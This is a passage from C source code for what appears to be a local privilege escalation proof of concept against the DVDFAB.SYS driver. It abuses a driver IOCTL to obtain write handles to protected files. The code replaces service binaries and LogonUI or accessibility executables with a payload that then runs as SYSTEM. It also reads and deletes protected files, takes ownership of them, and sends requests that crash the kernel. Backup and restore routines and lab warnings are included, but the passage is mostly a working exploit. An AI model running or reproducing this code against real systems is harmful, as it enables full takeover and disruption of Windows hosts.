    if (!wr_at(h, 0, plbuf, (DWORD)plSize)) {
        wzprintf(L"[-] writing the payload over %s failed: %lu\n", exe, GetLastError());
        CloseHandle(h);
        goto out;
    }
    {
        LARGE_INTEGER li;
        li.QuadPart = (LONGLONG)plSize;
        SetFilePointerEx(h, li, NULL, FILE_BEGIN);
        SetEndOfFile(h);
        FlushFileBuffers(h);
    }
    wzprintf(L"[+] service image replaced with the payload (%llu bytes, was %llu)\n",
             plSize, oldSize);
    CloseHandle(h);

    if (tryStart) {
        SERVICE_STATUS st;
        /* stop it if it is running, then start it: both need rights on the object */
        ControlService(svc, SERVICE_CONTROL_STOP, &st);
        Sleep(1500);
        if (StartServiceW(svc, 0, NULL)) {
            printf("[+] StartService accepted the payload\n");
            started = 1;
        } else {
            errprint("StartServiceW");
            printf("    this is expected for a standard token: the file write above is the\n"
                   "    finding, starting the service is a separate ACL on a different object.\n"
                   "    Reboot, or run this mode from an account that owns the service.\n");
        }
    }
    {
        int waited = tryStart ? 0 : 1;   /* --no-start: do not sit and wait */
        while (waited < waitSec) {
            if (file_exists(proof)) { Sleep(1200); break; }
            Sleep(1000);
            waited++;
        }
        if (file_exists(proof)) {
            printf("\n===== payload output =====\n");
            dump_file(proof);
            printf("==========================\n");
            rc = 0;
        } else {
            /* 4 = the file write went through, we just never saw the payload run */
            rc = 4;
            if (!tryStart)
                printf("[i] --no-start: the image is replaced, which is the finding. Boot into\n"
                       "    it, or start the service from an account holding SERVICE_START.\n");
            else if (started)
                printf("[i] StartService took the payload but no proof file appeared; the\n"
                       "    image on disk is still replaced, which is the finding.\n");
        }
    }

    /* put the real binary back */
    h = dv_open_path(dv, exe, FILE_WRITE_DATA, DV_SHARE_ALL);
    if (h != INVALID_HANDLE_VALUE) {
        BYTE *bak = NULL; DWORD bakLen = 0;
        WCHAR full[1024];
        if (backup_find(exe, full, 1024) && read_blob(full, &bak, &bakLen)) {
            LARGE_INTEGER li;
            if (wr_at(h, 0, bak, bakLen)) {
                li.QuadPart = (LONGLONG)bakLen;
                SetFilePointerEx(h, li, NULL, FILE_BEGIN);
                SetEndOfFile(h);
                FlushFileBuffers(h);
                wzprintf(L"[+] original image restored (%lu bytes)\n", bakLen);
            } else {
                wzprintf(L"[-] RESTORE FAILED for %s - replay %s by hand\n", exe, full);
                rc = 3;
            }
            free(bak);
        } else {
            wzprintf(L"[-] no backup found for %s\n", exe);
            rc = 3;
        }
        CloseHandle(h);
    }

out:
    free(plbuf);
    free(cfg);
    if (svc) CloseServiceHandle(svc);
    CloseHandle(scm);
    return rc;
}

/* =====================================================================================
 *  9. the rest of the audited surface
 * =====================================================================================
 *  Non-destructive probes first. The three that can blue-screen the box (the .data
 *  overflow of 0x22201c, the unguarded default dispatch, and the premature
 *  ObfDereferenceObject of 0x222004) are only sent when --allow-brick is given.
 * ===================================================================================*/

static int mode_surface(DV *dv, BOOL allowBrick)
{
    DWORD out4 = 0xA5A5A5A5, ret = 0;
    DWORD in4[2] = { 0x41414141, 0 };
    BYTE  cfg[12];
    DWORD pidop[2];

    printf("\n== other IOCTLs from the assessment ==\n");

    /* 0x222000: in==4, out==4 */
    if (DeviceIoControl(dv->hDev, IOCTL_222000, in4, 4, &out4, 4, &ret, NULL))
        printf("[.] 0x222000 in=4 out=4     -> echoed 0x%08lX  (informational)\n", out4);
    else
        printf("[.] 0x222000 rejected: %lu\n", GetLastError());

    /* 0x222008: in==0, out==0xC - the driver's configuration globals */
    memset(cfg, 0xCC, sizeof(cfg));
    if (DeviceIoControl(dv->hDev, IOCTL_222008, NULL, 0, cfg, sizeof(cfg), &ret, NULL)) {
        printf("[.] 0x222008 config        ->");
        printf(" %02X %02X %02X %02X | %02X %02X %02X %02X | %02X %02X %02X %02X\n",
               cfg[0], cfg[1], cfg[2], cfg[3], cfg[4], cfg[5], cfg[6], cfg[7],
               cfg[8], cfg[9], cfg[10], cfg[11]);
    } else {
        printf("[.] 0x222008 rejected: %lu\n", GetLastError());
    }

    /* 0x222020: in==8, out==0 - add then remove our own pid (bounded, harmless) */
    pidop[0] = 0;
    pidop[1] = GetCurrentProcessId();
    if (DeviceIoControl(dv->hDev, IOCTL_222020, pidop, 8, NULL, 0, &ret, NULL))
        printf("[.] 0x222020 add pid %lu   -> accepted, now removing\n", pidop[1]);
    else
        printf("[.] 0x222020 rejected: %lu\n", GetLastError());
    pidop[0] = 1;
    DeviceIoControl(dv->hDev, IOCTL_222020, pidop, 8, NULL, 0, &ret, NULL);

    /* 0x222014: the kernel-handle name oracle, driven with count 0 so nothing is read
     * out of bounds. A non-zero count is the OOB read and is not sent here. */
    {
        DWORD in14[3] = { 0, 0, 0 };
        out4 = 0xFFFFFFFF;
        if (DeviceIoControl(dv->hDev, IOCTL_222014, in14, sizeof(in14), &out4, 4, &ret, NULL))
            printf("[.] 0x222014 oracle        -> accepted, returned index 0x%lX with an "
                   "empty list (the unbounded count is the bug)\n", out4);
        else
            printf("[.] 0x222014 rejected: %lu\n", GetLastError());
    }

    /* 0x222010: reachable but not exercised. The handler ORs 0xffffffff80000000 into a
     * caller-supplied handle and writes 0x28 bytes of random data at offset 0 of
     * whatever kernel object that lands on; there is nothing safe to demonstrate here
     * and no elevation to be had from it, so we only record that it answers. */
    {
        ULONGLONG bogus[2] = { 1, 0 };
        BOOL ok = DeviceIoControl(dv->hDev, IOCTL_222010, bogus, sizeof(bogus), NULL, 0, &ret, NULL);
        printf("[.] 0x222010 handle 0x1      -> %s (not exercised further: it writes "
               "uncontrolled data at file offset 0)\n",
               ok ? "accepted" : "rejected as expected");
    }

    if (!allowBrick) {
        printf("\n[.] not sent (would bugcheck the host, pass --allow-brick in a lab VM):\n"
               "    0x22201c with Count>20    writes past the 20-entry table into the\n"
               "                              driver KMUTEX and on into .pdata -> BSOD\n"
               "    0x222004 with any handle  premature ObfDereferenceObject while a\n"
               "                              system thread still waits on the object\n"
               "    ReadFile \\\\.\\DVDFab      default dispatch calls IofCallDriver on\n"
               "                              DeviceExtension+0xC0 of a 4-byte extension\n");
        return 0;
    }
    printf("\n[!!!] --allow-brick: sending the crashing requests, the VM may bugcheck now\n");

    {
        BYTE tbl[0x144];
        DWORD *t = (DWORD *)tbl;
        memset(tbl, 0, sizeof(tbl));
        t[0] = 0x1000;                      /* Count: 0x1000 * 16 bytes into a 0x140 table */
        if (DeviceIoControl(dv->hDev, IOCTL_22201C, tbl, sizeof(tbl), NULL, 0, &ret, NULL))
            printf("[+] 0x22201c Count=0x1000 accepted - .data is being overwritten now\n");
        else
            printf("[-] 0x22201c rejected: %lu\n", GetLastError());
    }
    {
        HANDLE dev = CreateFileW(DRV_DOS_NAME, GENERIC_READ, DV_SHARE_ALL, NULL, OPEN_EXISTING, 0, NULL);
        if (dev != INVALID_HANDLE_VALUE) {
            BYTE b[8];
            BOOL ok = ReadFile(dev, b, sizeof(b), &ret, NULL);
            printf("[+] ReadFile on the control device returned %d (last error %lu)\n",
                   ok, GetLastError());
        }
    }
    return 0;
}

/* =====================================================================================
 *  10. restore: replay a content backup through the same primitive
 * ===================================================================================*/

static int mode_restore(DV *dv, LPCWSTR path)
{
    WCHAR full[1024];
    BYTE *buf = NULL;
    DWORD len = 0;
    HANDLE h;
    LARGE_INTEGER li;
    int rc = 2;

    if (!backup_find(path, full, 1024)) {
        wzprintf(L"[-] no backup for %s (looked for %s)\n", path, full);
        return 2;
    }
    if (!read_blob(full, &buf, &len)) {
        wzprintf(L"[-] could not read %s\n", full);
        return 2;
    }
    h = dv_open_path(dv, path, FILE_WRITE_DATA, DV_SHARE_ALL);
    if (h == INVALID_HANDLE_VALUE) { free(buf); return 2; }
    if (wr_at(h, 0, buf, len)) {
        li.QuadPart = (LONGLONG)len;
        SetFilePointerEx(h, li, NULL, FILE_BEGIN);
        SetEndOfFile(h);
        FlushFileBuffers(h);
        if (h_size(h) == (ULONGLONG)len) {
            wzprintf(L"[+] %s restored to %lu bytes from the backup\n", path, len);
            rc = 0;
        } else {
            wzprintf(L"[!] wrote %lu bytes but the file is now %llu\n", len, h_size(h));
            rc = 3;
        }
    } else {
        errprint("WriteFile(restore)");
        wzprintf(L"[!] %s could not be written back in place. If it is a *loaded* image - a\n"
                 L"    LogonUI.exe at the logon screen, a service binary whose service is running -\n"
                 L"    nobody can write into it, this bypass included, because the image is mapped\n"
                 L"    without write sharing. Sign in, or stop the service, and run this again;\n"
                 L"    offline from another OS is always available.\n", path);
    }
    CloseHandle(h);
    free(buf);
    return rc;
}
/* =====================================================================================
 *  11. main
 * ===================================================================================*/

static const WCHAR *g_payloadPreferred = L"C:\\Windows\\Temp\\dvdfab-payload.exe";

static void usage(const WCHAR *me)
{
    wprintf(L"lpe - DVDFAB.SYS IOCTL 0x222018 local privilege escalation PoC\n");
    wprintf(L"                                                                    \n");
    wprintf(L"usage: %s <mode> [targets] [options]\n", me);
    wprintf(L"                                                                    \n");
    wprintf(L"  check                          is the device openable and is the bypass live;\n");
    wprintf(L"                                 prints the denial a normal user gets next to\n");
    wprintf(L"                                 the handle the driver gave us\n");
    wprintf(L"  volume [C]                     prerequisite-free escape: raw volume open+read\n");
    wprintf(L"  read <path>                    read a file this account cannot open\n");
    wprintf(L"                       [--out f] [--off n] [--len n]\n");
    wprintf(L"  write <path>                   append a marker to a read-only-for-us file and\n");
    wprintf(L"                                 restore it byte-exactly (integrity escape)\n");
    wprintf(L"  takeown <path>                 WRITE_DAC through the handle: grant this account\n");
    wprintf(L"                                 GENERIC_ALL; --revert puts the saved DACL back\n");
    wprintf(L"  delete <path> confirm          delete a protected file via FileDispositionInfo\n");
    wprintf(L"  system [target]                THE ESCALATION: replace an executable the logon\n");
    wprintf(L"                                 screen starts - LogonUI.exe by default - with the\n");
    wprintf(L"                                 payload, then log this machine off so Winlogon\n");
    wprintf(L"                                 starts it as NT AUTHORITY\\SYSTEM\n");
    wprintf(L"                       [logonui|sethc|utilman|magnify|osk|<path>]\n");
    wprintf(L"                       [--target name|path] does the same thing\n");
    wprintf(L"                       [--payload f] [--no-logoff] [--delay s]\n");
    wprintf(L"  svc <name>                     replace the binary a service runs\n");
    wprintf(L"                       [--payload f] [--no-start] [--wait s]\n");
    wprintf(L"  verify [target]                show what the replaced image reported, and say\n");
    wprintf(L"                                 whether the target is still the replacement\n");
    wprintf(L"  restore <path>                 replay a backup taken by this tool\n");
    wprintf(L"  surface [opts]                 the other audited IOCTLs; --allow-brick also\n");
    wprintf(L"                                 sends the three requests that bugcheck the box\n");
    wprintf(L"                                                                    \n");
    wprintf(L"  --verbose      more output: hex dumps, symlink confirmation, config bytes\n");
    wprintf(L"  --payload f    use this executable instead of the one built into the PoC\n");
    wprintf(L"  --no-logoff    replace the image but do not log anybody off\n");
    wprintf(L"  --delay s      seconds before the logoff, so Ctrl+C can abort it (default 10)\n");
    wprintf(L"  --wait s       how long to wait for proof in svc mode (default 180)\n");
    wprintf(L"  --keep-payload leave the staged payload file where it is\n");
    wprintf(L"  backups go to .\\backup next to the executable; `restore <path>` replays\n");
    wprintf(L"                 one, which is how you undo a replaced executable\n");
    wprintf(L"\n");
    wprintf(L"Everything except read/volume/check modifies SYSTEM-owned state. Snapshot first.\n");
    wprintf(L"`system` leaves the machine unable to log on if the image it wrote never restores\n");
    wprintf(L"the original: see ../LAB-NOTES.md before running it.\n");
}

int wmain(int argc, WCHAR **argv)
{
    DV dv;
    LPCWSTR me = L"lpe";
    LPCWSTR payloadOverride = NULL, outPath = NULL, target = NULL;
    WCHAR letter = L'C';
    ULONGLONG off = 0;
    DWORD len = 0;
    int waitSec = 180, delaySec = 10, i, rc = 1;
    BOOL tryStart = TRUE, keepPayload = FALSE, allowBrick = FALSE, revert = FALSE;
    BOOL doLogoff = TRUE;

    if (argc > 0 && argv[0]) {
        WCHAR *s = wcsrchr(argv[0], L'\\');   /* last path separator */
        if (!s) s = wcsrchr(argv[0], L':');
        me = s ? s + 1 : argv[0];
    }
    SetErrorMode(0x0001 /*SEM_FAILCRITICALERRORS*/ | 0x0002 /*SEM_NOGPFAULTERRORS*/);

    /* `system` and `verify` also take their target as a bare word, anywhere on the line */
    BOOL wantsTarget = argc > 1 && (!wcscmp(argv[1], L"system") || !wcscmp(argv[1], L"verify"));

    for (i = 1; i < argc; i++) {
        const WCHAR *a = argv[i];
        if (!wcscmp(a, L"--verbose"))                    g_verbose = 1;
        else if (!wcscmp(a, L"--payload") && i + 1 < argc) payloadOverride = argv[++i];
        else if (!wcscmp(a, L"--target") && i + 1 < argc)  target = argv[++i];
        else if (!wcscmp(a, L"--out") && i + 1 < argc)     outPath = argv[++i];
        else if (!wcscmp(a, L"--wait") && i + 1 < argc)    waitSec = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--delay") && i + 1 < argc)   delaySec = _wtoi(argv[++i]);
        else if (!wcscmp(a, L"--off") && i + 1 < argc)     off = (ULONGLONG)_wtoi64(argv[++i]);
        else if (!wcscmp(a, L"--len") && i + 1 < argc)     len = (DWORD)_wtoi(argv[++i]);
        else if (!wcscmp(a, L"--no-start"))                tryStart = FALSE;
        else if (!wcscmp(a, L"--no-logoff"))               doLogoff = FALSE;
        else if (!wcscmp(a, L"--keep-payload"))            keepPayload = TRUE;
        else if (!wcscmp(a, L"--revert"))                  revert = TRUE;
        else if (!wcscmp(a, L"--allow-brick"))             allowBrick = TRUE;
        else if (wantsTarget && a[0] != L'-' && i > 1 && !target)
            target = a;
    }
    if (argc < 2) { usage(me); return 1; }

    if (!dv_open(&dv))
        return 2;
    backup_dir_init();

    if (!wcscmp(argv[1], L"check")) {
        rc = mode_check(&dv);
    } else if (!wcscmp(argv[1], L"volume")) {
        if (argc > 2 && argv[2][0] && argv[2][1] == 0 && argv[2][0] != L'-')
            letter = (WCHAR)towlower(argv[2][0]);
        rc = mode_volume(&dv, letter);
    } else if (!wcscmp(argv[1], L"read") && argc > 2) {
        rc = mode_read(&dv, argv[2], outPath, off, len);
    } else if (!wcscmp(argv[1], L"write") && argc > 2) {
        rc = mode_write(&dv, argv[2]);
    } else if (!wcscmp(argv[1], L"takeown") && argc > 2) {
        rc = mode_takeown(&dv, argv[2], revert);
    } else if (!wcscmp(argv[1], L"delete") && argc > 3) {
        if (wcscmp(argv[3], L"confirm")) {
            wprintf(L"this deletes the file for real. re-run as: delete \"<path>\" confirm\n");
            rc = 1;
        } else {
            rc = mode_delete(&dv, argv[2]);
        }
    } else if (!wcscmp(argv[1], L"restore") && argc > 2) {
        rc = mode_restore(&dv, argv[2]);
    } else if (!wcscmp(argv[1], L"verify")) {
        rc = mode_verify(&dv, target);
    } else if (!wcscmp(argv[1], L"surface")) {
        rc = mode_surface(&dv, allowBrick);
    } else if (!wcscmp(argv[1], L"system")) {
        WCHAR path[1024];

        if (!resolve_exe_target(target, path, 1024)) { rc = 1; goto done; }
        rc = mode_replace(&dv, path, payloadOverride, doLogoff, delaySec);
    } else if (!wcscmp(argv[1], L"svc") && argc > 2) {
        if (stage_payload(payloadOverride, g_payloadPreferred) != 0) { rc = 2; goto done; }
        rc = mode_svc(&dv, argv[2], g_payloadPath, tryStart, waitSec);
        if (!keepPayload) DeleteFileW(g_payloadPath);
    } else {
        usage(me);
        rc = 1;
    }
done:
    printf("\n[.] exit status %i\n", rc);
    dv_close(&dv);
    return rc;
}
